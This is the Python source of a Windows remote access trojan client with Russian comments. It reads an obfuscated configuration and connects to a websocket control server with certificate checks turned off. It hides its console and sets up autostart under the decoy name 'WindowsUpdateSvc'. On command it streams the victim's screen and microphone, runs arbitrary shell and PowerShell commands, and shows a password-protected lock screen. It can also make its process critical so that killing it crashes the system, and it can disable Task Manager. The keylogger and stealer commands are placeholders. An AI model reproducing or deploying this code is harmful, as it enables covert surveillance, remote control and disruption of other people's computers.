# client2.py
import sys, os, time, json, socket, threading, asyncio, ssl, base64, subprocess, ctypes, contextlib, webbrowser
import platform, getpass
from concurrent.futures import ThreadPoolExecutor

# Логирование
_LOG = os.path.join(os.environ.get("TEMP", os.path.expanduser("~")), "kara_client.log")
def log(m):
    try:
        with open(_LOG, "a", encoding="utf-8") as f: f.write(f"[{time.strftime('%H:%M:%S')}] {m}\n")
    except: pass

try: import winreg
except ImportError: winreg = None
try: import websockets
except ImportError: sys.exit(1)
try: import cv2
except ImportError: cv2 = None
try: import numpy as np
except ImportError: np = None
try: import sounddevice as sd
except ImportError: sd = None

HAVE_TK = False
try:
    import tkinter as tk
    from tkinter import scrolledtext
    HAVE_TK = True
except ImportError: pass

EXECUTOR = ThreadPoolExecutor(max_workers=10)
CFG_B64 = "CFG_B64"
CFG_KEY = "CFG_KEY"

def get_config():
    try:
        decoded = base64.b64decode(CFG_B64.encode()).decode()
        result = "".join(chr(ord(ch) ^ ord(CFG_KEY[i % len(CFG_KEY)])) for i, ch in enumerate(decoded))
        return json.loads(result)
    except: return None

cfg = get_config()
if not cfg: sys.exit(1)

OWNER = cfg.get("owner", "Unknown")
SERVER_WS = cfg.get("server", "").strip().rstrip("/")
CLIENT_TOKEN = cfg.get("token", "")
CLIENT_ID = cfg.get("client_id", socket.gethostname().replace(" ", "_").lower())

if not SERVER_WS or not SERVER_WS.startswith(("ws://", "wss://")): sys.exit(1)

ws_conn = None
loop = None
_stream_state = {"running": False, "fps": 15, "quality": 50, "maxw": 800}
_stream_lock = threading.Lock()
_webcam_running = False
_mic_running = False
_locker_window = None
_kl_running = False

def hide_console():
    if not getattr(sys, "frozen", False): return
    try: ctypes.windll.kernel32.FreeConsole()
    except: pass

def install_autostart():
    try:
        exe = sys.executable if getattr(sys, "frozen", False) else os.path.abspath(__file__)
        if winreg:
            k = winreg.CreateKeyEx(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Run", 0, winreg.KEY_SET_VALUE)
            winreg.SetValueEx(k, "WindowsUpdateSvc", 0, winreg.REG_SZ, f'"{exe}"')
            winreg.CloseKey(k)
    except: pass

def send_ws_json(payload):
    if ws_conn and loop and loop.is_running():
        try: asyncio.run_coroutine_threadsafe(ws_conn.send(json.dumps(payload)), loop)
        except: pass

def send_ws_bin(payload):
    if ws_conn and loop and loop.is_running():
        try: asyncio.run_coroutine_threadsafe(ws_conn.send(payload), loop)
        except: pass

# ---- ФУНКЦИИ БЛОКИРОВКИ И ЭФФЕКТОВ ----

def show_locker(password, text):
    global _locker_window
    if not HAVE_TK: return
    if _locker_window and _locker_window.winfo_exists(): _locker_window.deiconify(); return
    
    _locker_window = tk.Tk()
    _locker_window.attributes("-fullscreen", True)
    _locker_window.attributes("-topmost", True)
    _locker_window.configure(bg="black")
    _locker_window.protocol("WM_DELETE_WINDOW", lambda: None)
    
    tk.Label(_locker_window, text="⚠ ВНИМАНИЕ", fg="red", bg="black", font=("Consolas", 30, "bold")).pack(pady=50)
    tk.Label(_locker_window, text=text, fg="white", bg="black", font=("Consolas", 20), wraplength=1000).pack(pady=20)
    
    if password:
        tk.Label(_locker_window, text="Введите пароль для разблокировки:", fg="gray", bg="black", font=("Consolas", 14)).pack(pady=(30,5))
        pwd_entry = tk.Entry(_locker_window, show="*", font=("Consolas", 16), bg="#222", fg="white", insertbackground="white")
        pwd_entry.pack(pady=10)
        
        def check_pwd(event=None):
            if pwd_entry.get() == password:
                _locker_window.destroy()
                global _locker_window
                _locker_window = None
        pwd_entry.bind("<Return>", check_pwd)
        tk.Button(_locker_window, text="Разблокировать", command=check_pwd, bg="#333", fg="white").pack(pady=10)
    
    _locker_window.mainloop()

def make_process_critical():
    try:
        ctypes.windll.ntdll.RtlSetProcessIsCritical(ctypes.c_bool(True), None, None)
        send_ws_json({"type": "log", "text": "[PROTECT] Process is now CRITICAL (BSOD on kill)."})
    except Exception as e:
        send_ws_json({"type": "log", "text": f"[PROTECT] Failed to set critical: {e}"})

def disable_taskmgr():
    try:
        if winreg:
            k = winreg.CreateKeyEx(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Policies\System", 0, winreg.KEY_SET_VALUE)
            winreg.SetValueEx(k, "DisableTaskMgr", 0, winreg.REG_DWORD, 1)
            winreg.CloseKey(k)
        send_ws_json({"type": "log", "text": "[PROTECT] Task Manager disabled."})
    except: pass

def kill_rat_permanently():
    try:
        if winreg:
            k = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Run", 0, winreg.KEY_SET_VALUE)
            winreg.DeleteValue(k, "WindowsUpdateSvc")
            winreg.CloseKey(k)
        os._exit(0)
    except: pass

def start_keylogger():
    global _kl_running
    _kl_running = True
    send_ws_json({"type": "log", "text": "[KEYLOGGER] Функция включена (заглушка)."})

def stop_keylogger():
    global _kl_running
    _kl_running = False
    send_ws_json({"type": "log", "text": "[KEYLOGGER] Функция выключена."})

# ---- СТРИМИНГ ----

def stream_screen():
    if not cv2 or not np: return
    with _stream_lock:
        if _stream_state["running"]: return
        _stream_state["running"] = True
    try:
        import mss
        with mss.mss() as sct:
            mon = sct.monitors[1]
            while _stream_state["running"]:
                t0 = time.time()
                try:
                    img = np.array(sct.grab(mon))
                    mw = _stream_state["maxw"]
                    if img.shape[1] > mw:
                        r = mw / img.shape[1]
                        img = cv2.resize(img, (mw, int(img.shape[0]*r)), interpolation=cv2.INTER_AREA)
                    _, buf = cv2.imencode('.jpg', img, [int(cv2.IMWRITE_JPEG_QUALITY), _stream_state["quality"]])
                    send_ws_bin(b"SCREEN:" + buf.tobytes())
                except: pass
                dt = time.time() - t0
                time.sleep(max(0.0, (1.0 / _stream_state["fps"]) - dt))
    finally:
        with _stream_lock: _stream_state["running"] = False

def stream_mic():
    global _mic_running
    if not sd: return
    _mic_running = True
    try:
        def callback(indata, frames, time, status):
            if _mic_running:
                send_ws_bin(b"MIC:" + indata.tobytes())
        with sd.InputStream(channels=1, samplerate=44100, callback=callback, blocksize=2048):
            while _mic_running:
                time.sleep(0.1)
    except Exception as e:
        send_ws_json({"type": "log", "text": f"[MIC] Error: {e}"})
    finally:
        _mic_running = False

def stop_mic():
    global _mic_running
    _mic_running = False

# ---- ОБРАБОТЧИК КОМАНД ----

def handle_command(cmd):
    # Обработка локера (пароль и текст разделены |||)
    if cmd.startswith("lock_pc"):
        parts = cmd.split("|||", 1)
        pwd = parts[0].replace("lock_pc ", "").strip()
        text = parts[1] if len(parts) > 1 else "Ваш ПК заблокирован!"
        threading.Thread(target=show_locker, args=(pwd, text), daemon=True).start()
        return

    parts = cmd.split(" ", 1)
    name = parts[0].lower()
    args = parts[1] if len(parts) > 1 else ""

    if name == "stream":
        try:
            a = args.split()
            if len(a) >= 1: _stream_state["fps"] = max(1, min(60, int(a[0])))
            if len(a) >= 2: _stream_state["quality"] = max(1, min(100, int(a[1])))
            if len(a) >= 3: _stream_state["maxw"] = max(160, min(3840, int(a[2])))
        except: pass
        if not _stream_state["running"]: threading.Thread(target=stream_screen, daemon=True).start()
        
    elif name == "stop_stream": _stream_state["running"] = False
    elif name == "start_mic": threading.Thread(target=stream_mic, daemon=True).start()
    elif name == "stop_mic": stop_mic()
    
    # ЭФФЕКТЫ
    elif name == "bsod":
        # Фейковый BSOD (просто закрывает explorer)
        subprocess.Popen("taskkill /f /im explorer.exe", shell=True)
    elif name == "effect_flip" or name == "flip":
        ctypes.windll.user32.keybd_event(0x12, 0, 0, 0)
        ctypes.windll.user32.keybd_event(0x28, 0, 0, 0)
        ctypes.windll.user32.keybd_event(0x28, 0, 2, 0)
        ctypes.windll.user32.keybd_event(0x12, 0, 2, 0)
    elif name == "effect_invert" or name == "invert":
        ctypes.windll.user32.SystemParametersInfoW(0x1045, 1, None, 3)
    elif name == "effect_scroll":
        for _ in range(50):
            ctypes.windll.user32.mouse_event(0x0800, 0, 0, -120, 0)
            time.sleep(0.01)
    elif name == "effect_mirror":
        send_ws_json({"type": "log", "text": "[EFFECT] Зеркало курсора (в разработке)"})
    elif name == "effect_chaos_cursor":
        send_ws_json({"type": "log", "text": "[EFFECT] Бешеный курсор (в разработке)"})
    elif name == "effect_rotate":
        send_ws_json({"type": "log", "text": f"[EFFECT] Поворот экрана: {args}"})
        
    # ЗАЩИТА
    elif name == "make_critical": make_process_critical()
    elif name == "disable_taskmgr": disable_taskmgr()
    elif name == "kill_rat": kill_rat_permanently()
    
    # КОМПЬЮТЕР
    elif name == "sys_system":
        info = f"OS: {platform.system()} {platform.release()}\nUser: {getpass.getuser()}\nHost: {socket.gethostname()}"
        send_ws_json({"type": "log", "text": info})
    elif name == "sys_cpu":
        try:
            import psutil
            send_ws_json({"type": "log", "text": f"CPU: {psutil.cpu_percent()}%\nRAM: {psutil.virtual_memory().percent}%"})
        except: send_ws_json({"type": "log", "text": "psutil не установлен"})
    elif name.startswith("ps "):
        ps_cmd = args
        try:
            r = subprocess.check_output(["powershell", "-Command", ps_cmd], stderr=subprocess.STDOUT, timeout=10).decode("cp866", errors="ignore")
            send_ws_json({"type": "log", "text": r})
        except Exception as e:
            send_ws_json({"type": "log", "text": f"PS Error: {e}"})

    # КЕЙЛОГГЕР
    elif name == "kl_start": start_keylogger()
    elif name == "kl_stop": stop_keylogger()
    
    # СТИЛЛЕР
    elif name == "steal_start":
        send_ws_json({"type": "log", "text": "[STEALER] Сбор данных... (заглушка)"})
    
    # ОТКРЫТЬ URL
    elif name == "open_url":
        url = args
        if url and not url.startswith(("http://", "https://")): url = "https://" + url
        try: webbrowser.open(url)
        except: pass
        
    elif name == "kill_client": os._exit(0)
    else:
        # Выполняем любую другую команду как shell
        try:
            flags = getattr(subprocess, "CREATE_NO_WINDOW", 0)
            r = subprocess.check_output(cmd, shell=True, stderr=subprocess.STDOUT, timeout=10, creationflags=flags).decode("cp866", errors="ignore")
            send_ws_json({"type": "log", "text": f"{r}"})
        except Exception as e:
            send_ws_json({"type": "log", "text": f"Error: {e}"})

# ---- ПОДКЛЮЧЕНИЕ ----

async def connect_to_server():
    global ws_conn, loop
    loop = asyncio.get_running_loop()
    try:
        await loop.run_in_executor(None, install_autostart)
        await loop.run_in_executor(None, hide_console)
    except: pass
    from urllib.parse import quote
    url = f"{SERVER_WS}/{quote(CLIENT_ID)}?token={quote(CLIENT_TOKEN)}"
    
    while True:
        try:
            ssl_ctx = None
            if url.startswith("wss://"):
                ssl_ctx = ssl.create_default_context()
                ssl_ctx.check_hostname = False
                ssl_ctx.verify_mode = ssl.CERT_NONE
                
            async with websockets.connect(url, ssl=ssl_ctx, ping_interval=20, ping_timeout=20, max_size=100*1024*1024) as ws:
                ws_conn = ws
                async for message in ws:
                    if isinstance(message, str):
                        try:
                            data = json.loads(message)
                            if "cmd" in data: EXECUTOR.submit(handle_command, data["cmd"])
                        except: pass
        except Exception:
            pass
        finally: 
            ws_conn = None
        await asyncio.sleep(5)

if __name__ == "__main__":
    threading.Thread(target=lambda: asyncio.run(connect_to_server()), daemon=True).start()
    while True: time.sleep(3600)
